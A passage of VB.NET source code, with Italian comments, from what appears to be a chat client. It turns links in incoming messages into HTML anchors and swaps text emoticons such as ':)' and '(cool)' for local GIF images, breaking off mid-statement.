                        strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFT)))

                    Catch ex As Exception

                    End Try


                    ' qui estrapola il link
                    strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")

                    ' se questa var è nulla vuol dire che abbiamo solo il link
                    If strMessageLINK = "" Then


                        Try
                            ' qui recupera la stringa link che inizia con http://
                            strMessageLINK = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLEFT)))

                        Catch ex As Exception

                        End Try

                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                        'strMessageLINK & "</a></b></td></tr></table><br>", True)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & _
                        strMessageLINK & "</a></b></td></tr></table><br>")


                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                        'strMessageLINK & "</a></b></td></tr></table><br>"

                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                        'strMessageLINK & "</a></b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText

                    Else

                        Try
                            ' qui il testo che rimane
                            strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLINK))

                        Catch ex As Exception

                        End Try

                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>", True)


                        ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                        '**************************************************
                        strMessageLEFT = AggiungiEmoticons(strMessageLEFT)
                        strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & strMessageLEFT & " " & _
                        "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                        strMessageRIGHT & "</b></td></tr></table><br>")


                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>"



                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText


                    End If


                Else

                    ' QUI DEVE VALUTARE HTTPS.....
                    '******************************
                    ' se è nullo vuol dire che non c'è link nel messaggio o che inizia
                    ' con il link ....
                    '*****************************************************
                    If strMessageLEFThttps = "" Then


                        If Microsoft.VisualBasic.Left(strMessageOriginal, 8) = "https://" Then


                            Try
                                ' qui recupera la stringa link che inizia con http://
                                strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                                Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                            Catch ex As Exception

                            End Try

                            ' qui estrapola il link
                            strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")

                            ' se questa var è nulla vuol dire che abbiamo solo il link
                            If strMessageLINK = "" Then


                                Try
                                    ' qui recupera la stringa link che inizia con https://
                                    strMessageLINK = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                                    Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                                Catch ex As Exception

                                End Try

                                'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                                'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                                'strMessageLINK & "</a></b></td></tr></table><br>", True)


                                CreaTabChat(Mittente, Destinatario, _
                                strHeader & "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & _
                                strMessageLINK & "</a></b></td></tr></table><br>")



                                '' VERSO IL BASSO
                                'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                                'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                                'strMessageLINK & "</a></b></td></tr></table><br>"

                                ' VERSO L'ALTO
                                'WebBrowser1.DocumentText = _
                                'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                                'strMessageLINK & "</a></b></td></tr></table><br>" & _
                                'WebBrowser1.DocumentText


                            Else


                                Try
                                    ' qui il testo che rimane
                                    strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                                    Len(strMessageOriginal) - Len(strMessageLINK))

                                Catch ex As Exception

                                End Try

                                'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                                'strHeader & strMessageLEFThttps & " " & _
                                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                                'strMessageRIGHT & "</b></td></tr></table><br>", True)


                                ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                                '**************************************************
                                strMessageLEFThttps = AggiungiEmoticons(strMessageLEFThttps)
                                strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                                CreaTabChat(Mittente, Destinatario, _
                                strHeader & strMessageLEFThttps & " " & _
                                "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                                strMessageRIGHT & "</b></td></tr></table><br>")


                                '' VERSO IL BASSO
                                'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                                'strHeader & strMessageLEFThttps & " " & _
                                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                                'strMessageRIGHT & "</b></td></tr></table><br>"

                                ' VERSO L'ALTO
                                'WebBrowser1.DocumentText = _
                                'strHeader & strMessageLEFThttps & " " & _
                                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                                'strMessageRIGHT & "</b></td></tr></table><br>" & _
                                'WebBrowser1.DocumentText


                            End If


                        Else

                            'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                            'strHeader & strMessageOriginal & "</b></td></tr></table><br>", True)



                            ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                            '**************************************************
                            strMessageOriginal = AggiungiEmoticons(strMessageOriginal)


                            CreaTabChat(Mittente, Destinatario, _
                            strHeader & strMessageOriginal & "</b></td></tr></table><br>")


                            '' VERSO IL BASSO
                            'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                            'strHeader & strMessageOriginal & "</b></td></tr></table><br>"

                            ' VERSO L'ALTO
                            'WebBrowser1.DocumentText = _
                            'strHeader & strMessageOriginal & "</b></td></tr></table><br>" & _
                            'WebBrowser1.DocumentText


                        End If


                        ' c'è link...
                    Else


                        Try
                            ' qui recupera la stringa link che inizia con http://
                            strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLEFT)))

                        Catch ex As Exception

                        End Try

                        ' qui estrapola il link
                        strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")


                        Try
                            ' qui il testo che rimane
                            strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLEFT) - 1 - Len(strMessageLINK))

                        Catch ex As Exception

                        End Try

                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>", True)


                        ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                        '**************************************************
                        strMessageLEFT = AggiungiEmoticons(strMessageLEFT)
                        strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & strMessageLEFT & " " & _
                        "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                        strMessageRIGHT & "</b></td></tr></table><br>")


                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>"

                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText


                    End If




                End If


                ' c'è link...
            Else


                Try

                    ' estrapola il link con testo se c'è a dx
                    strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                    Len(strMessageOriginal) - Len(strMessageLEFT)))

                Catch ex As Exception

                End Try


                ' qui guarda se c'è testo a dx
                strMessageRIGHT = FROMDxTOSx_ReturnDx(strMessageLINKtmp1, " ")

                ' se non ritorna nulla a dx vuol dire che non c'è testo
                If strMessageRIGHT = "" Then


                    Try

                        ' qui recupera la stringa link che inizia con http://
                        strMessageLINK = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFT)))


                    Catch ex As Exception

                    End Try


                    ' se non c'è testo da errore (length=0)
                    Try

                        ' qui il testo che rimane
                        strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFT) - 1 - Len(strMessageLINK))

                    Catch ex As Exception

                    End Try



                    ' c'è testo a dx
                Else


                    Try

                        ' qui recupera la stringa link che inizia con http://
                        strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFT)))

                    Catch ex As Exception

                    End Try


                    ' qui estrapola il link
                    strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")


                    Try

                        ' qui il testo che rimane
                        strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFT) - 1 - Len(strMessageLINK))

                    Catch ex As Exception

                    End Try



                End If



                'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                'strHeader & strMessageLEFT & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>", True)


                ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                '**************************************************
                strMessageLEFT = AggiungiEmoticons(strMessageLEFT)
                strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                CreaTabChat(Mittente, Destinatario, _
                strHeader & strMessageLEFT & " " & _
                "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                strMessageRIGHT & "</b></td></tr></table><br>")



                '' VERSO IL BASSO
                'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                'strHeader & strMessageLEFT & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>"

                ' VERSO L'ALTO
                'WebBrowser1.DocumentText = _
                'strHeader & strMessageLEFT & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>" & _
                'WebBrowser1.DocumentText



            End If



        End If


        '' da abilitare se è attivo il collegamento al file scc.html
        ''************************************************************
        'WebBrowser1.Refresh()

        ' da abilitare se è attivo WEBROWSER.DOCUMENT
        'WebBrowser1.Document.Body.ScrollTop = WebBrowser1.Document.Body.ScrollTop + 50000
        'WebBrowser1.Document.Body.ScrollIntoView(False)



    End Sub


    Public Function AggiungiEmoticons(ByVal Testo As String) As String


        ' QUESTA FUNZIONE VERIFICA SE CI SONO I TRACCIATI ABBREVIATI E NON
        ' DELLE EMOTICONS E LI SOSTITUISCE CON UN TAG IMG HTML CHE PUNTA
        ' ALLA IMMAGINE IN LOCALE DENTRO LA ROOT DEL PROGRAMMA E 
        ' RESTITUISCE IL TESTO COSì MODIFICATO PER FARLO PARSERIZZARE
        ' DEL WEBBROWSER
        '*****************************************************************



        ' (crypto)
        '**********************************
        If (Testo.Contains("(crypto)")) Then _
        Testo = ReplaceTesto(Testo, "(crypto)", "0171-crypto.gif")

        If (Testo.Contains("(cc)")) Then _
        Testo = ReplaceTesto(Testo, "(cc)", "0171-crypto.gif")



        ' (smile)
        '**********************************
        If (Testo.Contains(":)")) Then _
        Testo = ReplaceTesto(Testo, ":)", "0100-smile.gif")

        If (Testo.Contains(":-)")) Then _
        Testo = ReplaceTesto(Testo, ":-)", "0100-smile.gif")

        If (Testo.Contains(":=)")) Then _
        Testo = ReplaceTesto(Testo, ":=)", "0100-smile.gif")

        If (Testo.Contains("(smile)")) Then _
        Testo = ReplaceTesto(Testo, "(smile)", "0100-smile.gif")



        ' (sadsmile)
        '**********************************
        If (Testo.Contains(":(")) Then _
        Testo = ReplaceTesto(Testo, ":(", "0101-sadsmile.gif")

        If (Testo.Contains(":-(")) Then _
        Testo = ReplaceTesto(Testo, ":-(", "0101-sadsmile.gif")

        If (Testo.Contains("=(")) Then _
        Testo = ReplaceTesto(Testo, "=(", "0101-sadsmile.gif")

        If (Testo.Contains("(sadsmile)")) Then _
        Testo = ReplaceTesto(Testo, "(sadsmile)", "0101-sadsmile.gif")



        ' (bigsmile)
        '**********************************
        If (Testo.Contains(":D")) Then _
        Testo = ReplaceTesto(Testo, ":D", "0102-bigsmile.gif")

        If (Testo.Contains(":-D")) Then _
        Testo = ReplaceTesto(Testo, ":-D", "0102-bigsmile.gif")

        If (Testo.Contains(":=D")) Then _
        Testo = ReplaceTesto(Testo, ":=D", "0102-bigsmile.gif")

        If (Testo.Contains(":d")) Then _
        Testo = ReplaceTesto(Testo, ":d", "0102-bigsmile.gif")

        If (Testo.Contains(":-d")) Then _
        Testo = ReplaceTesto(Testo, ":-d", "0102-bigsmile.gif")

        If (Testo.Contains(":=d")) Then _
        Testo = ReplaceTesto(Testo, ":=d", "0102-bigsmile.gif")

        If (Testo.Contains("(bigsmile)")) Then _
        Testo = ReplaceTesto(Testo, "(bigsmile)", "0102-bigsmile.gif")




        ' (cool)
        '**********************************
        If (Testo.Contains("8)")) Then _
        Testo = ReplaceTesto(Testo, "8)", "0103-cool.gif")

        If (Testo.Contains("8-)")) Then _
        Testo = ReplaceTesto(Testo, "8-)", "0103-cool.gif")

        If (Testo.Contains("8=)")) Then _
        Testo = ReplaceTesto(Testo, "8=)", "0103-cool.gif")

        If (Testo.Contains("B)")) Then _
        Testo = ReplaceTesto(Testo, "B)", "0103-cool.gif")

        If (Testo.Contains("B-)")) Then _
        Testo = ReplaceTesto(Testo, "B-)", "0103-cool.gif")

        If (Testo.Contains("B=)")) Then _
        Testo = ReplaceTesto(Testo, "B=)", "0103-cool.gif")

        If (Testo.Contains("(cool)")) Then _
        Testo = ReplaceTesto(Testo, "(cool)", "0103-cool.gif")



        ' (surprised)
        '**********************************
        If (Testo.Contains(":o")) Then _
        Testo = ReplaceTesto(Testo, ":o", "0104-surprised.gif")

        If (Testo.Contains(":-o")) Then _
        Testo = ReplaceTesto(Testo, ":-o", "0104-surprised.gif")

        If (Testo.Contains(":=o")) Then _
        Testo = ReplaceTesto(Testo, ":=o", "0104-surprised.gif")

        If (Testo.Contains(":O")) Then _
        Testo = ReplaceTesto(Testo, ":O", "0104-surprised.gif")

        If (Testo.Contains(":-O")) Then _
        Testo = ReplaceTesto(Testo, ":-O", "0104-surprised.gif")

        If (Testo.Contains(":=O")) Then _
        Testo = ReplaceTesto(Testo, ":=O", "0104-surprised.gif")

        If (Testo.Contains("(surprised)")) Then _
        Testo = ReplaceTesto(Testo, "(surprised)", "0104-surprised.gif")




        ' (wink)
        '**********************************
        If (Testo.Contains(";)")) Then _
        Testo = ReplaceTesto(Testo, ";)", "0105-wink.gif")

        If (Testo.Contains(";-) ")) Then _
        Testo = ReplaceTesto(Testo, ";-)", "0105-wink.gif")

        If (Testo.Contains(";=)")) Then _
        Testo = ReplaceTesto(Testo, ";=)", "0105-wink.gif")

        If (Testo.Contains("(wink)")) Then _
        Testo = ReplaceTesto(Testo, "(wink)", "0105-wink.gif")




        ' (crying)
        '**********************************
        If (Testo.Contains(";(")) Then _
        Testo = ReplaceTesto(Testo, ";(", "0106-crying.gif")

        If (Testo.Contains(";-(")) Then _
        Testo = ReplaceTesto(Testo, ";-(", "0106-crying.gif")

        If (Testo.Contains(";=(")) Then _
        Testo = ReplaceTesto(Testo, ";=(", "0106-crying.gif")

        If (Testo.Contains("(crying)")) Then _
        Testo = ReplaceTesto(Testo, "(crying)", "0106-crying.gif")




        ' (sweat) 
        '**********************************
        If (Testo.Contains("(:|")) Then _
        Testo = ReplaceTesto(Testo, "(:|", "0107-sweating.gif")

        If (Testo.Contains("(sweat)")) Then _
        Testo = ReplaceTesto(Testo, "(sweat)", "0107-sweating.gif")




        ' (speechless) 
        '**********************************
        If (Testo.Contains(":|")) Then _
        Testo = ReplaceTesto(Testo, ":|", "0108-speechless.gif")

        If (Testo.Contains(":-|")) Then _
        Testo = ReplaceTesto(Testo, ":-|", "0108-speechless.gif")

        If (Testo.Contains(":=|")) Then _
        Testo = ReplaceTesto(Testo, ":=|", "0108-speechless.gif")

        If (Testo.Contains("(speechless)")) Then _
        Testo = ReplaceTesto(Testo, "(speechless)", "0108-speechless.gif")




        ' (kiss) 
        '**********************************
        If (Testo.Contains(":*")) Then _
        Testo = ReplaceTesto(Testo, ":*", "0109-kiss.gif")

        If (Testo.Contains(":-*")) Then _
        Testo = ReplaceTesto(Testo, ":-*", "0109-kiss.gif")

        If (Testo.Contains(":=*")) Then _
        Testo = ReplaceTesto(Testo, ":=*", "0109-kiss.gif")

        If (Testo.Contains("(kiss)")) Then _
        Testo = ReplaceTesto(Testo, "(kiss)", "0109-kiss.gif")


        ' (tongueout) 
        '**********************************
        If (Testo.Contains(":p")) Then _
        Testo = ReplaceTesto(Testo, ":p", "0110-tongueout.gif")

        If (Testo.Contains(":-p")) Then _
        Testo = ReplaceTesto(Testo, ":-p", "0110-tongueout.gif")

        If (Testo.Contains(":=p")) Then _
        Testo = ReplaceTesto(Testo, ":=p", "0110-tongueout.gif")

        If (Testo.Contains(":P")) Then _
        Testo = ReplaceTesto(Testo, ":P", "0110-tongueout.gif")

        If (Testo.Contains(":-P")) Then _
        Testo = ReplaceTesto(Testo, ":-P", "0110-tongueout.gif")

        If (Testo.Contains(":=P")) Then _
        Testo = ReplaceTesto(Testo, ":=P", "0110-tongueout.gif")

        If (Testo.Contains("(tongueout)")) Then _
        Testo = ReplaceTesto(Testo, "(tongueout)", "0110-tongueout.gif")


        ' (blush)
        '**********************************
        If (Testo.Contains(":$")) Then _
        Testo = ReplaceTesto(Testo, ":$", "0111-blush.gif")

        If (Testo.Contains(":-$")) Then _
        Testo = ReplaceTesto(Testo, ":-$", "0111-blush.gif")

        If (Testo.Contains(":=$")) Then _
        Testo = ReplaceTesto(Testo, ":=$", "0111-blush.gif")

        If (Testo.Contains(":" & Chr(34) & ">")) Then _
            Testo = ReplaceTesto(Testo, ":" & Chr(34) & ">", "0111-blush.gif")

        If (Testo.Contains("(blush)")) Then _
        Testo = ReplaceTesto(Testo, "(blush)", "0111-blush.gif")



        ' (wondering)
        '**********************************
        If (Testo.Contains(":^)")) Then _
        Testo = ReplaceTesto(Testo, ":^)", "0112-wondering.gif")

        If (Testo.Contains("(wondering)")) Then _
        Testo = ReplaceTesto(Testo, "(wondering)", "0112-wondering.gif")
    


        ' (sleepy)
        '**********************************
        If (Testo.Contains("|-)")) Then _
        Testo = ReplaceTesto(Testo, "|-)", "0113-sleepy.gif")

        If (Testo.Contains("I-)")) Then _
        Testo = ReplaceTesto(Testo, "I-)", "0113-sleepy.gif")

        If (Testo.Contains("I=)")) Then _
        Testo = ReplaceTesto(Testo, "I=)", "0113-sleepy.gif")

        If (Testo.Contains("|-)")) Then _
        Testo = ReplaceTesto(Testo, "|-)", "0113-sleepy.gif")

        If (Testo.Contains("(snooze)")) Then _
        Testo = ReplaceTesto(Testo, "(snooze)", "0113-sleepy.gif")

        If (Testo.Contains("(sleepy)")) Then _
        Testo = ReplaceTesto(Testo, "(sleepy)", "0113-sleepy.gif")



        ' (dull)
        '**********************************
        If (Testo.Contains("|(")) Then _
        Testo = ReplaceTesto(Testo, "|(", "0114-dull.gif")

        If (Testo.Contains("|-(")) Then _
        Testo = ReplaceTesto(Testo, "|-(", "0114-dull.gif")

        If (Testo.Contains("|=(")) Then _
        Testo = ReplaceTesto(Testo, "|=(", "0114-dull.gif")

        If (Testo.Contains("(dull)")) Then _
        Testo = ReplaceTesto(Testo, "(dull)", "0114-dull.gif")



        ' (inlove)
        '**********************************
        If (Testo.Contains("(inlove)")) Then _
        Testo = ReplaceTesto(Testo, "(inlove)", "0115-inlove.gif")



        ' (evilgrin)
        '**********************************
        If (Testo.Contains("]:)")) Then _
        Testo = ReplaceTesto(Testo, "]:)", "0116-evilgrin.gif")

        If (Testo.Contains(">:)")) Then _
        Testo = ReplaceTesto(Testo, ">:)", "0116-evilgrin.gif")

        If (Testo.Contains("(grin) ")) Then _
        Testo = ReplaceTesto(Testo, "(grin) ", "0116-evilgrin.gif")

        If (Testo.Contains("(evilgrin)")) Then _
        Testo = ReplaceTesto(Testo, "(evilgrin)", "0116-evilgrin.gif")



        ' (talk)
        '**********************************
        If (Testo.Contains("(talk)")) Then _
        Testo = ReplaceTesto(Testo, "(talk)", "0117-talking.gif")

        If (Testo.Contains("(talking)")) Then _
        Testo = ReplaceTesto(Testo, "(talking)", "0117-talking.gif")



        ' (yawn)
        '**********************************
        If (Testo.Contains("(yawn)")) Then _
        Testo = ReplaceTesto(Testo, "(yawn)", "0118-yawn.gif")

        If (Testo.Contains("|-()")) Then _
        Testo = ReplaceTesto(Testo, "|-()", "0118-yawn.gif")



        ' (puke)
        '**********************************
        If (Testo.Contains("(puke)")) Then _
        Testo = ReplaceTesto(Testo, "(puke)", "0119-puke.gif")

        If (Testo.Contains(":&")) Then _
        Testo = ReplaceTesto(Testo, ":&", "0119-puke.gif")

        If (Testo.Contains(":-&")) Then _
        Testo = ReplaceTesto(Testo, ":-&", "0119-puke.gif")

        If (Testo.Contains(":=&")) Then _
        Testo = ReplaceTesto(Testo, ":=&", "0119-puke.gif")



        ' (doh)
        '**********************************
        If (Testo.Contains("(doh)")) Then _
        Testo = ReplaceTesto(Testo, "(doh)", "0120-doh.gif")



        ' (angry)
        '**********************************
        If (Testo.Contains(":@")) Then _
        Testo = ReplaceTesto(Testo, ":@", "0121-angry.gif")

        If (Testo.Contains(":-@")) Then _
        Testo = ReplaceTesto(Testo, ":-@", "0121-angry.gif")

        If (Testo.Contains(":=@")) Then _
        Testo = ReplaceTesto(Testo, ":=@", "0121-angry.gif")

        If (Testo.Contains("x(")) Then _
        Testo = ReplaceTesto(Testo, "x(", "0121-angry.gif")

        If (Testo.Contains("x-(")) Then _
        Testo = ReplaceTesto(Testo, "x-(", "0121-angry.gif")

        If (Testo.Contains("x=(")) Then _
        Testo = ReplaceTesto(Testo, "x=(", "0121-angry.gif")

        If (Testo.Contains("X(")) Then _
        Testo = ReplaceTesto(Testo, "X(", "0121-angry.gif")

        If (Testo.Contains("X-(")) Then _
        Testo = ReplaceTesto(Testo, "X-(", "0121-angry.gif")

        If (Testo.Contains("X=(")) Then _
        Testo = ReplaceTesto(Testo, "X=(", "0121-angry.gif")

        If (Testo.Contains("(angry)")) Then _
        Testo = ReplaceTesto(Testo, "(angry)", "0121-angry.gif")



        ' (itwasntme)
        '**********************************
        If (Testo.Contains("(wasntme)")) Then _
        Testo = ReplaceTesto(Testo, "(wasntme)", "0122-itwasntme.gif")


        ' (party)
        '**********************************
        If (Testo.Contains("(party)")) Then _
        Testo = ReplaceTesto(Testo, "(party)", "0123-party.gif")


        ' (worried)
        '**********************************
        If (Testo.Contains(":s")) Then _
        Testo = ReplaceTesto(Testo, ":s", "0124-worried.gif")

        If (Testo.Contains(":-s")) Then _
        Testo = ReplaceTesto(Testo, ":-s", "0124-worried.gif")

        If (Testo.Contains(":=s")) Then _
        Testo = ReplaceTesto(Testo, ":=s", "0124-worried.gif")

        If (Testo.Contains(":S")) Then _
        Testo = ReplaceTesto(Testo, ":S", "0124-worried.gif")

        If (Testo.Contains(":-S")) Then _
        Testo = ReplaceTesto(Testo, ":-S", "0124-worried.gif")

        If (Testo.Contains(":=S")) Then _
        Testo = ReplaceTesto(Testo, ":=S", "0124-worried.gif")

        If (Testo.Contains("(worried)")) Then _
        Testo = ReplaceTesto(Testo, "(worried)", "0124-worried.gif")



        ' (mmm)
        '**********************************
        If (Testo.Contains("(mm)")) Then _
        Testo = ReplaceTesto(Testo, "(mm)", "0125-mmm.gif")



        ' (nerd)
        '**********************************
        If (Testo.Contains("8|")) Then _
        Testo = ReplaceTesto(Testo, "8|", "0126-nerd.gif")

        If (Testo.Contains("8-|")) Then _
        Testo = ReplaceTesto(Testo, "8-|", "0126-nerd.gif")

        If (Testo.Contains("8=|")) Then _
        Testo = ReplaceTesto(Testo, "8=|", "0126-nerd.gif")

        If (Testo.Contains("B|")) Then _
        Testo = ReplaceTesto(Testo, "B|", "0126-nerd.gif")

        If (Testo.Contains("B-|")) Then _
        Testo = ReplaceTesto(Testo, "B-|", "0126-nerd.gif")

        If (Testo.Contains("B=|")) Then _
        Testo = ReplaceTesto(Testo, "B=|", "0126-nerd.gif")

        If (Testo.Contains("(nerd)")) Then _
        Testo = ReplaceTesto(Testo, "(nerd)", "0126-nerd.gif")



        ' (lipssealed)
        '**********************************
        If (Testo.Contains(":x")) Then _
        Testo = ReplaceTesto(Testo, ":x", "0127-lipssealed.gif")

        If (Testo.Contains(":-x")) Then _
        Testo = ReplaceTesto(Testo, ":-x", "0127-lipssealed.gif")

        If (Testo.Contains(":=x")) Then _
        Testo = ReplaceTesto(Testo, ":=x", "0127-lipssealed.gif")

        If (Testo.Contains(":X")) Then _
        Testo = ReplaceTesto(Testo, ":X", "0127-lipssealed.gif")

        If (Testo.Contains(":-X")) Then _
        Testo = ReplaceTesto(Testo, ":-X", "0127-lipssealed.gif")

        If (Testo.Contains(":=X")) Then _
        Testo = ReplaceTesto(Testo, ":=X", "0127-lipssealed.gif")

        If (Testo.Contains(":#")) Then _
        Testo = ReplaceTesto(Testo, ":#", "0127-lipssealed.gif")

        If (Testo.Contains(":-#")) Then _
        Testo = ReplaceTesto(Testo, ":-#", "0127-lipssealed.gif")

        If (Testo.Contains(":=#")) Then _
        Testo = ReplaceTesto(Testo, ":=#", "0127-lipssealed.gif")

        If (Testo.Contains("(lipssealed)")) Then _
        Testo = ReplaceTesto(Testo, "(lipssealed)", "0127-lipssealed.gif")



        ' (hi)
        '**********************************
        If (Testo.Contains("(hi)")) Then _
        Testo = ReplaceTesto(Testo, "(hi)", "0128-hi.gif")


        ' (call)
        '**********************************
        If (Testo.Contains("(call)")) Then _
        Testo = ReplaceTesto(Testo, "(call)", "0129-call.gif")



        ' (devil)
        '**********************************
        If (Testo.Contains("(devil)")) Then _
        Testo = ReplaceTesto(Testo, "(devil)", "0130-devil.gif")

        If (Testo.Contains("(6)")) Then _
        Testo = ReplaceTesto(Testo, "(6)", "0130-devil.gif")



        ' (angel)
        '**********************************
        If (Testo.Contains("(angel)")) Then _
        Testo = ReplaceTesto(Testo, "(angel)", "0131-angel.gif")

        If (Testo.Contains("(a)")) Then _
        Testo = ReplaceTesto(Testo, "(a)", "0131-angel.gif")

        If (Testo.Contains("(A)")) Then _
        Testo = ReplaceTesto(Testo, "(A)", "0131-angel.gif")


        ' (envy)
        '**********************************
        If (Testo.Contains("(envy)")) Then _
        Testo = ReplaceTesto(Testo, "(envy)", "0132-envy.gif")

       
        ' (wait)
        '**********************************
        If (Testo.Contains("(wait)")) Then _
        Testo = ReplaceTesto(Testo, "(wait)", "0133-wait.gif")



        ' (bear)
        '**********************************
        If (Testo.Contains("(bear)")) Then _
        Testo = ReplaceTesto(Testo, "(bear)", "0134-bear.gif")

        If (Testo.Contains("(hug)")) Then _
        Testo = ReplaceTesto(Testo, "(hug)", "0134-bear.gif")


        ' (makeup)
        '**********************************
        If (Testo.Contains("(makeup)")) Then _
        Testo = ReplaceTesto(Testo, "(makeup)", "0135-makeup.gif")

        If (Testo.Contains("(kate)")) Then _
        Testo = ReplaceTesto(Testo, "(kate)", "0135-makeup.gif")


        ' (giggle)
        '**********************************
        If (Testo.Contains("(giggle)")) Then _
        Testo = ReplaceTesto(Testo, "(giggle)", "0136-giggle.gif")

        If (Testo.Contains("(chuckle)")) Then _
        Testo = ReplaceTesto(Testo, "(chuckle)", "0136-giggle.gif")


        ' (clapping)
        '**********************************
        If (Testo.Contains("(clap)")) Then _
        Testo = ReplaceTesto(Testo, "(clap)", "0137-clapping.gif")



        ' (think)
        '**********************************
        If (Testo.Contains("(think)")) Then _
